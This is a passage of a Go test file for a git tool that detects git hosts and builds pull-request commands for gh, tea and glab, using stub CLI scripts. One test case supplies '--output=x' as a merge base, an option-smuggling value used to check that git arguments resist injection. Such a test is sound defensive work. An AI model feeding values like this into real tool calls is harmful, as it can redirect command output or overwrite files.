// Host detection and the host CLIs' vocabulary. What these cover is the seam
// where a GitHub-only program learned there are other hosts: getting it wrong
// means running a GitHub client against somebody else's git host, or refusing work
// that never needed a host-specific client at all.

// Copyright © 2026 Jim Collier [ID: 2უNაɘ«҂թȹɤξπ๙¿ձϖ]
// Licensed under The MIT License (MIT). Full text at:
//	https://mit-license.org/
// SPDX-License-Identifier: MIT

package main

import (
	"context"
	"encoding/pem"
	"errors"
	"fmt"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/yottacore/gitsby/internal/kit/gittest"
)

// Only spellings that need no ssh_config lookup: an alias would send this to a
// real ssh, and what the box outside answers is not this test's business.
func TestParseRemote(t *testing.T) { // [dbg5z]
	tests := []struct {
		url, host, owner, name string
	}{
		{"https://github.com/octocat/hello.git", "github.com", "octocat", "hello"},
		{"https://github.com/octocat/hello", "github.com", "octocat", "hello"},
		{"https://user:token@github.com/octocat/hello.git", "github.com", "octocat", "hello"},
		{"git@github.com:octocat/hello.git", "github.com", "octocat", "hello"},
		{"https://git.example.com/octocat/hello.git", "git.example.com", "octocat", "hello"},
		{"https://git.example.com:3000/octocat/hello.git", "git.example.com", "octocat", "hello"},
		// A Gitea served under a subpath: the owner is the segment above the repo,
		// and the instance routing above that says nothing about who owns it.
		{"https://git.example.com/gitea/octocat/hello.git", "git.example.com", "octocat", "hello"},
		// A host with no repo under it still names the host - which is what decides
		// whether a git host CLI is the right tool, independently of the repo.
		{"https://git.example.com/octocat", "git.example.com", "", ""},
		{"/srv/local/repo.git", "", "", ""},
		{`C:\srv\repo`, "", "", ""},
		{"C:/srv/repo", "", "", ""},
		{"", "", "", ""},
	}
	for _, tc := range tests {
		got := parseRemote(tc.url, nil)
		if got.host != tc.host || got.owner != tc.owner || got.name != tc.name {
			t.Errorf("parseRemote(%q) = {%q %q %q}, want {%q %q %q}",
				tc.url, got.host, got.owner, got.name, tc.host, tc.owner, tc.name)
		}
	}
}

// GH_HOST is how gh itself is pointed at an Enterprise instance. Reading it here
// is what keeps an Enterprise user out of the "not GitHub, so no pull requests"
// path they don't belong in.
func TestIsGitHubHost(t *testing.T) { // [dbg60]
	tests := []struct {
		host, ghHost string
		want         bool
	}{
		{"github.com", "", true},
		{"GitHub.com", "", true}, // hostnames don't care about case
		{"git.example.com", "", false},
		{"", "", false},
		{"github.example.com", "github.example.com", true},
		{"github.com", "github.example.com", true}, // GH_HOST adds a host, never removes one
		{"git.example.com", "github.example.com", false},
	}
	for _, tc := range tests {
		t.Setenv("GH_HOST", tc.ghHost)
		if got := isGitHubHost(tc.host); got != tc.want {
			t.Errorf("isGitHubHost(%q) with GH_HOST=%q = %v, want %v", tc.host, tc.ghHost, got, tc.want)
		}
	}
}

func TestHostURL(t *testing.T) { // [dcpv1]
	tests := []struct{ host, target, proto, want string }{
		{"github.com", "octocat/hello", "https", "https://github.com/octocat/hello.git"},
		{"github.com", "octocat/hello", "ssh", "git@github.com:octocat/hello.git"},
		{"git.example.com", "octocat/hello", "https", "https://git.example.com/octocat/hello.git"},
		{"git.example.com", "octocat/hello", "ssh", "git@git.example.com:octocat/hello.git"},
		{"", "octocat/hello", "https", ""},
		{"github.com", "", "https", ""},
	}
	for _, tc := range tests {
		if got := hostURL(tc.host, tc.target, tc.proto); got != tc.want {
			t.Errorf("hostURL(%q, %q, %q) = %q, want %q", tc.host, tc.target, tc.proto, got, tc.want)
		}
	}
}

// tea's tsv writer quotes every cell, header names included. Left quoted, every
// lookup misses and every value takes the quotes into whatever it is compared
// against - which reads as "no such pull request" rather than as a parse problem.
func TestParseTeaTable(t *testing.T) { // [dcpv2]
	out := "\"index\"\t\"head\"\t\"state\"\n\"7\"\t\"feature-x\"\t\"open\"\n\"9\"\t\"acct:forked\"\t\"closed\"\n"
	records := parseTeaTable(out)
	if len(records) != 2 {
		t.Fatalf("parseTeaTable gave %d records, want 2", len(records))
	}
	if records[0]["index"] != "7" || records[0]["head"] != "feature-x" || records[0]["state"] != "open" {
		t.Errorf("first record = %v", records[0])
	}
	if records[1]["state"] != "closed" {
		t.Errorf("second record state = %q, want \"closed\"", records[1]["state"])
	}
	// A header with no rows under it is not a record, and neither is nothing at all.
	// Both have to read as "couldn't tell" rather than as "no such thing".
	for _, empty := range []string{"", "\"index\"\t\"head\"\n", "\n"} {
		if got := parseTeaTable(empty); len(got) != 0 {
			t.Errorf("parseTeaTable(%q) = %v, want none", empty, got)
		}
	}
}

// A head branch on a fork is spelled 'owner:branch'. What we compare against, and
// later hand to git, is the branch on its own.
func TestHeadBranchName(t *testing.T) { // [dbg61]
	tests := []struct{ head, want string }{
		{"feature-x", "feature-x"},
		{"acct:feature-x", "feature-x"},
		{"acct:feature/x", "feature/x"},
		{"", ""},
	}
	for _, tc := range tests {
		if got := headBranchName(tc.head); got != tc.want {
			t.Errorf("headBranchName(%q) = %q, want %q", tc.head, got, tc.want)
		}
	}
}

// An account's credentials are only credentials where that account banks. A config
// that never mentions a host means github.com, because that is all there was when
// every such config was written.
func TestAccountServesHost(t *testing.T) { // [dbg62]
	tests := []struct {
		name, configured, host string
		want                   bool
	}{
		{"unstated host is github.com", "", "github.com", true},
		{"unstated host is not somebody else's", "", "git.example.com", false},
		{"stated host matches", "git.example.com", "git.example.com", true},
		{"stated host is not github.com", "git.example.com", "github.com", false},
		{"hostnames don't care about case", "Git.Example.com", "git.example.com", true},
		{"no host at all serves nothing", "", "", false},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			a := newApp(newPrinter())
			a.acct.name = "work"
			a.cfg.values = map[string]string{}
			if tc.configured != "" {
				a.cfg.values["account.work.host"] = tc.configured
			}
			if got := a.accountServesHost(tc.host); got != tc.want {
				t.Errorf("accountServesHost(%q) with host=%q = %v, want %v",
					tc.host, tc.configured, got, tc.want)
			}
		})
	}
}

// The variable a token is exported under. A Gitea token must never end up in
// GH_TOKEN: gh reads that one, and every child process would inherit a credential
// for a host gh will happily try to use it on.
func TestTokenEnvVar(t *testing.T) { // [dbg63]
	if got := tokenEnvVar("github.com"); got != "GH_TOKEN" {
		t.Errorf("tokenEnvVar(github.com) = %q, want GH_TOKEN", got)
	}
	if got := tokenEnvVar("git.example.com"); got == "GH_TOKEN" {
		t.Errorf("tokenEnvVar(git.example.com) = %q, which gh would pick up", got)
	}
}

// gh reads only GH_ENTERPRISE_TOKEN for an Enterprise Server host, and only GH_TOKEN
// for github.com and a *.ghe.com tenant, so the token has to go where gh looks for
// the host it's pointed at. Reproduced against gh 2.96 with GH_HOST set to each.
func TestTokenEnvVarFollowsGhHost(t *testing.T) { // [dfgvm]
	for _, tc := range []struct{ ghHost, host, want string }{
		{"", "github.com", "GH_TOKEN"},
		{"ghe.example.test", "github.com", "GH_TOKEN"},
		{"ghe.example.test", "ghe.example.test", "GH_ENTERPRISE_TOKEN"},
		{"GHE.Example.Test", "ghe.example.test", "GH_ENTERPRISE_TOKEN"},
		{"acme.ghe.com", "acme.ghe.com", "GH_TOKEN"},
		{"github.localhost", "github.localhost", "GH_TOKEN"},
		{"ghe.example.test", "git.example.test", "GITSBY_GRANT_TOKEN"},
		{"", "ghe.example.test", "GITSBY_GRANT_TOKEN"},
	} {
		t.Setenv("GH_HOST", tc.ghHost)
		if got := tokenEnvVar(tc.host); got != tc.want {
			t.Errorf("GH_HOST=%q: tokenEnvVar(%q) = %q, want %q", tc.ghHost, tc.host, got, tc.want)
		}
	}
}

// The pull-request vocabulary per tool. These are what both the preview and the
// command read, so a disagreement here is a plan promising something else.
func TestPrArgsPerTool(t *testing.T) { // [dbg64]
	for _, tc := range []struct {
		tool  hostTool
		first string
	}{
		{toolGh, "pr"},
		{toolTea, "pulls"},
	} {
		a := newApp(newPrinter())
		a.pr.tool, a.pr.num = tc.tool, "7"
		for label, args := range map[string][]string{
			"list":    a.prListArgs(),
			"approve": a.prApproveArgs(),
			"merge":   a.prMergeArgs(),
		} {
			if len(args) == 0 || args[0] != tc.first {
				t.Errorf("%v %s args = %v, want first word %q", tc.tool, label, args, tc.first)
			}
		}
	}
	// gh deletes the merged branch as part of its own merge; tea does not, so the
	// sweep is a separate call there and must not be invented for gh.
	gh := newApp(newPrinter())
	gh.pr.tool, gh.pr.num = toolGh, "7"
	if got := gh.prCleanArgs(); got != nil {
		t.Errorf("gh prCleanArgs = %v, want none - its merge already deletes the branch", got)
	}
	tea := newApp(newPrinter())
	tea.pr.tool, tea.pr.num = toolTea, "7"
	if got := tea.prCleanArgs(); len(got) == 0 {
		t.Error("tea prCleanArgs is empty, so 'pr ok' would merge and leave the branch standing")
	}
}

// The plan's create line is the run's call with some flags left out, never with
// a flag of its own: every option it names is in the call, with the same value
// after it. glab's base is --target-branch, which a shared --base hid.
func TestPrCreateDispFlags(t *testing.T) { // [dfnbg]
	t.Chdir(t.TempDir()) // glab's -R reads origin, and this repo's isn't the test's
	for _, tool := range []hostTool{toolGh, toolTea, toolGlab} {
		a := newApp(newPrinter())
		a.pr.tool, a.pr.cli, a.pr.sub, a.pr.headBranch, a.pr.title = tool, "cli", "create", "feat", "My title"
		a.git.mergeTarget.set("dev")
		args := a.prCreateArgs()
		// The title is last, and quoted, so it's split off whole.
		front, title, _ := strings.Cut(strings.TrimPrefix(a.prCreateDisp(), "cli "), " --title ")
		disp := append(strings.Fields(front), "--title", title)
		if verb := strings.Fields(a.prCreateVerb()); !slices.Equal(args[:len(verb)], verb) || !slices.Equal(disp[:len(verb)], verb) {
			t.Errorf("tool %d: verb %q, args %q, plan %q", tool, verb, args, disp)
		}
		named := 0
		for i, word := range disp {
			if !strings.HasPrefix(word, "--") || i+1 >= len(disp) {
				continue
			}
			named++
			at := slices.Index(args, word)
			if at < 0 || at+1 >= len(args) || shellWord(args[at+1], word == "--title") != disp[i+1] {
				t.Errorf("tool %d: the plan names %s %s, the call is %q", tool, word, disp[i+1], args)
			}
		}
		if named != 2 {
			t.Errorf("tool %d: plan %q names %d options, want the base and the title", tool, disp, named)
		}
	}
}

// glab's merge deletes only the git host's copy of the branch, and so does gh's once -R names the repo, so pr ok deletes ours after it. tea's clean, and gh with no repo to name, take both.
func TestPrLocalCleanArgs(t *testing.T) { // [dfnbh]
	_, clone := gittest.Repo(t)
	gittest.Git(t, clone, "checkout", "-q", "-b", "feat")
	gittest.Git(t, clone, "push", "-q", "-u", "origin", "feat")
	gittest.Git(t, clone, "push", "-q", "origin", "feat:other")
	t.Chdir(clone)
	try := func(name string, tool hostTool, head string, want []string) {
		t.Run(name, func(t *testing.T) {
			a := newApp(newPrinter())
			a.pr.tool, a.pr.sub, a.pr.headBranch, a.pr.baseBranch = tool, "ok", head, "main"
			if got := a.prLocalCleanArgs(); !slices.Equal(got, want) {
				t.Errorf("prLocalCleanArgs() = %q, want %q", got, want)
			}
		})
	}
	try("glab, standing on it", toolGlab, "feat", []string{"branch", "-D", "feat"})
	try("gh", toolGh, "feat", nil)
	try("tea", toolTea, "feat", nil)
	try("glab, no local copy", toolGlab, "gone", nil)
	gittest.Git(t, clone, "checkout", "-q", "main")
	try("glab, from elsewhere", toolGlab, "feat", []string{"branch", "-D", "feat"})
	// Standing on it while it tracks another branch, pr ok stays and pulls, so
	// git couldn't delete it.
	gittest.Git(t, clone, "checkout", "-q", "feat")
	gittest.Git(t, clone, "branch", "-q", "--set-upstream-to", "origin/other")
	try("glab, staying on it", toolGlab, "feat", nil)
	// gh 2.96 skips the local delete when -R is given, which ghArgs gives for a GitHub origin.
	gittest.Git(t, clone, "remote", "set-url", "origin", "git@github.com:me/proj.git")
	try("gh on GitHub, staying on it", toolGh, "feat", nil)
	gittest.Git(t, clone, "checkout", "-q", "main")
	try("gh on GitHub, from elsewhere", toolGh, "feat", []string{"branch", "-D", "feat"})
}

// A fork's PR proposes the fork's branch, which shares at most a name with ours,
// so no tool's merge or clean deletes a branch for it. gh's --delete-branch would
// still take ours. Origin's own branch still goes.
func TestPrForkDeletesNothing(t *testing.T) { // [dfq0v]
	_, clone := gittest.Repo(t)
	gittest.Git(t, clone, "branch", "-q", "feat")
	t.Chdir(clone)
	deletes := map[string]bool{"--delete-branch": true, "--remove-source-branch": true}
	for _, tool := range []hostTool{toolGh, toolTea, toolGlab} {
		for _, fork := range []bool{false, true} {
			a := newApp(newPrinter())
			a.pr.tool, a.pr.num, a.pr.sub, a.pr.headBranch, a.pr.baseBranch, a.pr.fork = tool, "7", "ok", "feat", "main", fork
			merge := a.prMergeArgs()
			deleted := slices.ContainsFunc(merge, func(arg string) bool { return deletes[arg] }) || a.prCleanArgs() != nil || a.prLocalCleanArgs() != nil
			if deleted == fork {
				t.Errorf("tool %d, fork %v: merge %q, clean %q, local clean %q", tool, fork, merge, a.prCleanArgs(), a.prLocalCleanArgs())
			}
			if !slices.Contains(merge, "7") {
				t.Errorf("tool %d, fork %v: merge %q doesn't name the PR", tool, fork, merge)
			}
		}
	}
}

// pr create's open-PR check reads each tool's list, which has a fork's PR from a branch of the same name too, and that one isn't this branch's.
func TestOwnOpenPr(t *testing.T) { // [dg689]
	for _, c := range []struct {
		tool hostTool
		out  string
		want string
	}{
		{toolGh, `[{"isCrossRepository":false,"number":12}]`, "12"},
		{toolGh, `[{"isCrossRepository":true,"number":11}]`, ""},
		{toolGh, `[{"number":11,"isCrossRepository":true},{"title":"x","number":12,"isCrossRepository":false}]`, "12"},
		{toolGh, "[\n  {\n    \"isCrossRepository\": false,\n    \"number\": 4\n  }\n]\n", "4"},
		{toolGh, `[]`, ""},
		{toolGh, `[{"number":12}]`, ""},
		{toolGh, `12`, ""},
		{toolGh, ``, ""},
		{toolGlab, `[{"iid":3,"source_project_id":7,"target_project_id":7}]`, "3"},
		{toolGlab, `[{"iid":3,"source_project_id":41,"target_project_id":7}]`, ""},
		{toolGlab, `[{"iid":3,"source_project_id":41,"target_project_id":7},{"iid":4,"source_project_id":7,"target_project_id":7}]`, "4"},
		{toolGlab, `[]`, ""},
		{toolTea, "\"index\"\t\"head\"\n\"5\"\t\"feat\"\n", "5"},
		{toolTea, "\"index\"\t\"head\"\n\"5\"\t\"someone:feat\"\n", ""},
		{toolTea, "\"index\"\t\"head\"\n\"5\"\t\"delete:feat\"\n\"6\"\t\"feat\"\n", "6"},
		{toolTea, "\"index\"\t\"head\"\n\"5\"\t\"other\"\n", ""},
	} {
		if got := ownOpenPr(c.tool, c.out, "feat"); got != c.want {
			t.Errorf("tool %d, %q: ownOpenPr() = %q, want %q", c.tool, c.out, got, c.want)
		}
	}
}

// Every gh pull request call names origin. gh's own pick is upstream in a fork's clone, where origin's own pull request is a cross-repository one there, and the open-PR check passed over it.
func TestGhNamesOrigin(t *testing.T) { // [dg81x]
	_, clone := gittest.Repo(t)
	t.Chdir(clone)
	gittest.Git(t, clone, "remote", "set-url", "origin", "git@github.com:me/proj.git")
	gittest.Git(t, clone, "remote", "add", "upstream", "https://github.com/them/proj.git")
	gittest.Git(t, clone, "config", "remote.upstream.gh-resolved", "base")
	ghLog := logCalls(t, "gh", `case "$1 $2" in "pr list") echo '[{"number":5,"isCrossRepository":false}]' ;; "pr view") printf 'feat\ndev\nOPEN\nfalse\n' ;; esac`)
	a := newApp(newPrinter())
	a.pr.tool, a.pr.cli, a.pr.sub, a.pr.num, a.pr.headBranch, a.pr.title = toolGh, "gh", "create", "5", "feat", "T"
	a.git.mergeTarget.set("dev")
	calls := map[string][]string{"list": a.prListArgs(), "create": a.prCreateArgs(), "approve": a.prApproveArgs(), "merge": a.prMergeArgs()}
	for i, view := range a.prViewArgs() {
		calls[fmt.Sprint("view ", i)] = view
	}
	a.pr.fork = true
	calls["fork merge"] = a.prMergeArgs()
	for label, args := range calls {
		if !slices.Equal(args[len(args)-2:], []string{"-R", "github.com/me/proj"}) {
			t.Errorf("%s: gh %q doesn't name origin", label, args)
		}
	}
	if got := a.openPrForBranch("feat"); got != "5" {
		t.Errorf("openPrForBranch = %q, want 5", got)
	}
	if head, _, _, _, err := a.readPr(); err != nil || head != "feat" {
		t.Errorf("readPr = %q, %v", head, err)
	}
	if n, all := callsTo(t, ghLog, " -R github.com/me/proj"), callsTo(t, ghLog, ""); n != 2 || all != 2 {
		t.Errorf("%d of %d gh reads named origin, want 2 of 2", n, all)
	}
	// Nothing to name: gh does its own lookup, as before.
	gittest.Git(t, clone, "remote", "set-url", "origin", filepath.Join(t.TempDir(), "o.git"))
	a = newApp(newPrinter())
	a.pr.tool, a.pr.num = toolGh, "5"
	if got := a.prApproveArgs(); slices.Contains(got, "-R") {
		t.Errorf("a local origin gave gh %q", got)
	}
}

// tea takes main's remote, then upstream, ahead of origin, unless told. And tea 0.9.2 reads no flag after the PR number, so that goes last.
func TestTeaNamesOrigin(t *testing.T) { // [dg9ea]
	teaLog := logCalls(t, "tea", `case "$*" in "pulls list --remote origin --state open"*) printf '"index"\t"head"\n"5"\t"feat"\n' ;; "pulls list --remote origin --state all"*"--page 1") printf '"index"\t"head"\t"base"\t"state"\n"5"\t"feat"\t"dev"\t"open"\n' ;; esac`)
	a := newApp(newPrinter())
	a.pr.tool, a.pr.cli, a.pr.sub, a.pr.num, a.pr.headBranch, a.pr.title = toolTea, "tea", "create", "5", "feat", "T"
	a.git.mergeTarget.set("dev")
	calls := map[string][]string{"list": a.prListArgs(), "create": a.prCreateArgs(), "approve": a.prApproveArgs(), "merge": a.prMergeArgs(), "clean": a.prCleanArgs()}
	for i, view := range a.prViewArgs() {
		calls[fmt.Sprint("view ", i)] = view
	}
	a.pr.fork = true
	calls["fork merge"] = a.prMergeArgs()
	for label, args := range calls {
		at := slices.Index(args, "--remote")
		if at < 1 || at+1 >= len(args) || args[at+1] != "origin" || slices.ContainsFunc(args[:at], func(w string) bool { return strings.HasPrefix(w, "-") || w == "5" }) {
			t.Errorf("%s: tea %q doesn't name origin ahead of its other words", label, args)
		}
		if n := slices.Index(args, "5"); n >= 0 && n != len(args)-1 {
			t.Errorf("%s: tea %q has a word after the PR number", label, args)
		}
	}
	if got := a.openPrForBranch("feat"); got != "5" {
		t.Errorf("openPrForBranch = %q, want 5", got)
	}
	if head, base, _, _, err := a.readPr(); err != nil || head != "feat" || base != "dev" {
		t.Errorf("readPr = %q, %q, %v", head, base, err)
	}
	if n, all := callsTo(t, teaLog, " --remote origin"), callsTo(t, teaLog, ""); n != 2 || all != 2 {
		t.Errorf("%d of %d tea reads named origin, want 2 of 2", n, all)
	}
}

// The state block names the PR's branch and its base, since the merge line
// names neither. pr create's plan line names its base already.
func TestPrOkLine(t *testing.T) { // [dfq5d]
	for _, tc := range []struct {
		sub, head, base string
		fork            bool
		want            string
	}{
		{"ok", "hotfix/x", "dev", false, "#7 from hotfix/x into dev"},
		{"ok", "feat", "main", false, "#7 from feat into main"},
		{"ok", "main", "dev", true, "#7 from a fork's main into dev"},
		{"ok", "feat", "", false, ""},
		{"create", "feat", "dev", false, ""},
	} {
		a := newApp(newPrinter())
		a.pr.num, a.pr.sub, a.pr.headBranch, a.pr.baseBranch, a.pr.fork = "7", tc.sub, tc.head, tc.base, tc.fork
		if got := a.prOkLine(); got != tc.want {
			t.Errorf("%s %s into %q, fork %v: prOkLine() = %q, want %q", tc.sub, tc.head, tc.base, tc.fork, got, tc.want)
		}
	}
}

// 'pr <n>' is the PR and its diff. gh takes a call for each. tea has no diff, and its detail view ignores --fields and --output, so it gets neither, and git shows the diff.
func TestPrViewArgsPerTool(t *testing.T) { // [dd5ga]
	t.Chdir(t.TempDir()) // gh's -R reads origin, and this repo's isn't the test's
	for _, tc := range []struct {
		name string
		tool hostTool
		want [][]string
	}{
		{"gh", toolGh, [][]string{{"pr", "view", "7"}, {"pr", "diff", "7"}}},
		{"tea", toolTea, [][]string{{"pulls", "--remote", "origin", "7"}}},
	} {
		a := newApp(newPrinter())
		a.pr.tool, a.pr.num = tc.tool, "7"
		if got := a.prViewArgs(); !slices.EqualFunc(got, tc.want, slices.Equal) {
			t.Errorf("%s prViewArgs = %q, want %q", tc.name, got, tc.want)
		}
	}
}

// tea's detail view, pulls <n>, prints its own layout whatever --fields and --output say, in every release, so readPr finds the PR in the list, a page at a time. tea before 0.12.0 drops --page and --limit and repeats the first page, and a PR past it is refused naming the release that pages. A number above the newest is refused off the first page, with either tea, and one missing below it after the page it would be on (2026120718074692).
func TestReadTeaPr(t *testing.T) { // [dganx]
	teaLog := logCalls(t, "tea", `case "$1 $2" in "pulls list") ;; *) printf '\n  # #1 Some title (open)\n  @me created 2026-12-07 15:52\t**dev** <- **b1**\n' ; exit 0 ;; esac
page=1 ; limit=30
while [ $# -gt 0 ] ; do case "$1" in --page) page=$2 ;; --limit) limit=$2 ;; esac ; shift ; done
[ -n "$TEA_NOPAGE" ] && { page=1 ; limit=30 ; }
printf '"index"\t"head"\t"base"\t"state"\n'
i=$((120 - (page - 1) * limit)) ; n=0
while [ $i -ge 1 ] && [ $n -lt $limit ] ; do
	head=b$i ; state=open
	[ $i -eq 9 ] && head=someone:main
	[ $i -eq 8 ] && state=merged
	[ $i -eq 30 ] || printf '"%s"\t"%s"\t"dev"\t"%s"\n' $i $head $state
	i=$((i - 1)) ; n=$((n + 1))
done`)
	for _, tc := range []struct {
		num, noPage, head, state string
		fork                     bool
		calls                    int
		refusal                  string
	}{
		{"118", "", "b118", "open", false, 1, ""},
		{"7", "", "b7", "open", false, 3, ""},
		{"007", "", "b7", "open", false, 3, ""},
		{"9", "", "main", "open", true, 3, ""},
		{"8", "", "b8", "merged", false, 3, ""},
		{"121", "", "", "", false, 1, "There's no PR #121. The newest is #120."},
		{"0121", "", "", "", false, 1, "There's no PR #0121. The newest is #120."},
		{"99999999999999999999999", "", "", "", false, 4, "Can't read PR #99999999999999999999999"},
		{"30", "", "", "", false, 2, "Can't read PR #30"},
		{"30", "1", "", "", false, 2, "update tea to 0.12.0 or later"},
		{"0", "", "", "", false, 4, "Can't read PR #0"},
		{"120", "", "b120", "open", false, 1, ""},
		{"100", "1", "b100", "open", false, 1, ""},
		{"121", "1", "", "", false, 1, "There's no PR #121."},
		{"7", "1", "", "", false, 2, "update tea to 0.12.0 or later"},
	} {
		t.Setenv("TEA_NOPAGE", tc.noPage)
		if err := os.Remove(teaLog); err != nil && !os.IsNotExist(err) {
			t.Fatal(err)
		}
		a := newApp(newPrinter())
		a.pr.tool, a.pr.cli, a.pr.num = toolTea, "tea", tc.num
		head, base, state, fork, err := a.readPr()
		label := fmt.Sprintf("PR %s, paging dropped %q", tc.num, tc.noPage)
		if tc.refusal != "" {
			if err == nil || !strings.Contains(err.Error(), tc.refusal) {
				t.Errorf("%s: err = %v, want one saying %q", label, err, tc.refusal)
			}
		} else if err != nil || head != tc.head || base != "dev" || state != tc.state || fork != tc.fork {
			t.Errorf("%s: readPr = %q, %q, %q, %v, %v; want %q, dev, %q, %v", label, head, base, state, fork, err, tc.head, tc.state, tc.fork)
		}
		if n, all := callsTo(t, teaLog, "pulls list --remote origin --state all --fields index,head,base,state --output tsv --limit 50 --page "), callsTo(t, teaLog, ""); n != tc.calls || all != tc.calls {
			t.Errorf("%s: %d of %d tea calls were list pages, want %d", label, n, all, tc.calls)
		}
	}
}

// And the command runs every call, not just the first.
func TestCmdPrViewRunsEachCall(t *testing.T) { // [dd5gb]
	if !inPath("true") {
		t.Skip("no 'true' to stand in for gh")
	}
	t.Chdir(t.TempDir()) // gh's -R reads origin, and this repo's isn't the test's
	p, out, _ := testPrinter()
	a := newApp(p)
	a.pr.tool, a.pr.num, a.pr.cli = toolGh, "7", "true"
	if err := a.cmdPrView(); err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"true pr view 7 ...", "true pr diff 7 ..."} {
		if !strings.Contains(out.String(), want) {
			t.Errorf("%q never ran %q", out, want)
		}
	}
}

// tea has no diff, so pr <n> on Gitea fetches the PR's head from refs/pull/<n>/head, and diffs from the merge base Gitea stored: a fork's PR has no branch on origin, the base moved on after the branch point, and this clone has no copy of the base. Once the PR is merged the base holds its head, and only the stored merge base still gives its diff. The head alone is fetched, and brings that one with it, so a base deleted since doesn't matter. Without one, git finds the merge base from the base fetched by name, and a clone of main alone gets no copy of it that nothing updates (2026120718074445).
func TestTeaPrDiff(t *testing.T) { // [dgaqv]
	origin, clone := gittest.Repo(t)
	commit := func(file string) string {
		if err := os.WriteFile(filepath.Join(clone, file), []byte(file+" line\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		gittest.Git(t, clone, "add", file)
		gittest.Git(t, clone, "commit", "-q", "-m", file)
		return strings.TrimSpace(gittest.Git(t, clone, "rev-parse", "HEAD"))
	}
	gittest.Git(t, clone, "switch", "-q", "-c", "dev")
	forkPoint := commit("shared.txt")
	gittest.Git(t, clone, "push", "-q", "origin", "dev")
	gittest.Git(t, clone, "switch", "-q", "-c", "feat")
	prTip := commit("pr.txt")
	gittest.Git(t, clone, "push", "-q", "origin", "HEAD:refs/pull/7/head")
	gittest.Git(t, clone, "switch", "-q", "dev")
	commit("later.txt")
	gittest.Git(t, clone, "push", "-q", "origin", "dev")
	gittest.Git(t, clone, "merge", "-q", "--no-ff", "-m", "merged", "feat")
	merged := strings.TrimSpace(gittest.Git(t, clone, "rev-parse", "HEAD"))
	// A clone of main alone, which has none of dev's commits, the stored merge base included, and whose fetch maps no other branch.
	single := filepath.Join(filepath.Dir(clone), "single")
	gittest.Git(t, "", "clone", "-q", "--single-branch", "-b", "main", origin, single)
	t.Chdir(single)
	logCalls(t, "tea", `case "$1 $2" in "pulls list") case "$*" in *base-commit*) printf '"index"\t"head"\t"base"\t"state"\t"base-commit"\n"7"\t"someone:feat"\t"%s"\t"open"\t"%s"\n' "${TEA_BASE:-dev}" "${TEA_MB:-}" ;; *) exit 1 ;; esac ;; esac`)
	headFetch := "git fetch --quiet origin refs/pull/7/head ..."
	baseFetch := "git fetch --quiet origin refs/heads/dev ..."
	fromBase := "FETCH_HEAD..." + prTip
	for _, tc := range []struct {
		num, base, mergeBase, from, refusal string
		fetchesBase                         bool
		push                                string
	}{
		{"7", "gone", forkPoint, forkPoint + " FETCH_HEAD", "", false, ""},
		{"7", "dev", forkPoint, forkPoint + " FETCH_HEAD", "", false, ""},
		{"007", "dev", forkPoint, forkPoint + " FETCH_HEAD", "", false, ""},
		{"7", "dev", "", fromBase, "", true, ""},
		{"7", "dev", "--output=x", fromBase, "", true, ""},
		{"7", "dev", "main", fromBase, "", true, ""},
		{"7", "dev", strings.Repeat("e", 40), fromBase, "", true, ""},
		{"7", "gone", "", "", "git fetch", true, ""},
		{"7", "dev", forkPoint, forkPoint + " FETCH_HEAD", "", false, merged + ":refs/heads/dev"},
		{"7", "dev", forkPoint, forkPoint + " FETCH_HEAD", "", false, ":refs/heads/dev"},
	} {
		if tc.push != "" {
			gittest.Git(t, clone, "push", "-q", "origin", tc.push)
		}
		t.Setenv("TEA_BASE", tc.base)
		t.Setenv("TEA_MB", tc.mergeBase)
		label := "PR " + tc.num + " into " + tc.base + " from " + tc.mergeBase + " after push " + tc.push
		outFile := filepath.Join(t.TempDir(), "out")
		f, err := os.Create(outFile) // #nosec G304 -- the test's own temp folder
		if err != nil {
			t.Fatal(err)
		}
		p, said, _ := testPrinter()
		a := newApp(p)
		a.pr.tool, a.pr.cli, a.pr.num = toolTea, "tea", tc.num
		stdout := os.Stdout
		os.Stdout = f
		err = a.cmdPrView()
		os.Stdout = stdout
		_ = f.Close()
		diff, _ := os.ReadFile(outFile) // #nosec G304 -- the test's own temp folder
		// Older git, such as Apple's 2.39, gives a single-branch clone its own origin/HEAD.
		if refs := gittest.Git(t, single, "for-each-ref", "--format=%(refname)", "refs/remotes/origin/"); strings.TrimSpace(strings.Replace(refs, "refs/remotes/origin/HEAD\n", "", 1)) != "refs/remotes/origin/main" {
			t.Errorf("%s: origin's refs here are %q, want main's alone", label, refs)
		}
		if tc.refusal != "" {
			if err == nil || !strings.Contains(err.Error(), tc.refusal) {
				t.Errorf("%s: err = %v, want one naming %q", label, err, tc.refusal)
			}
			continue
		}
		if err != nil {
			t.Fatalf("%s: %v", label, err)
		}
		for _, want := range []string{headFetch, "git diff --no-relative --no-textconv --no-ext-diff --ignore-submodules=none " + tc.from + " -- ..."} {
			if !strings.Contains(said.String(), want) {
				t.Errorf("%s: %q never announced %q", label, said, want)
			}
		}
		if strings.Contains(said.String(), "+refs/") || strings.Contains(said.String(), baseFetch) != tc.fetchesBase {
			t.Errorf("%s: %q, want the base fetched by name only for git's own merge base (%v)", label, said, tc.fetchesBase)
		}
		if !strings.Contains(string(diff), "+pr.txt line") || strings.Contains(string(diff), "later.txt") || strings.Contains(string(diff), "shared.txt") {
			t.Errorf("%s: diff is %q, want pr.txt alone", label, diff)
		}
		if got := strings.TrimSpace(gittest.Git(t, single, "rev-parse", "FETCH_HEAD")); !tc.fetchesBase && got != prTip {
			t.Errorf("%s: FETCH_HEAD is %s, want %s", label, got, prTip)
		}
	}
}

// Which login the identity gate compares against. 'ghAccount' is a GitHub login and
// says nothing about who you are anywhere else, so keying the gate on it alone left
// every non-GitHub account uncompared - which is a gate that quietly stopped
// guarding rather than one that said it could not.
func TestAccountWho(t *testing.T) { // [dbg6d]
	tests := []struct {
		name, ghAccount, user, host, want string
	}{
		{"ghAccount answers for GitHub", "alice", "", "github.com", "alice"},
		{"and for nowhere else", "alice", "", "git.example.test", ""},
		{"user answers for any host", "", "gitfriend", "git.example.test", "gitfriend"},
		{"user wins where both are given", "alice", "gitfriend", "github.com", "gitfriend"},
		{"nothing named is no claim to check", "", "", "git.example.test", ""},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			a := newApp(newPrinter())
			a.acct.name, a.acct.ghWho = "work", tc.ghAccount
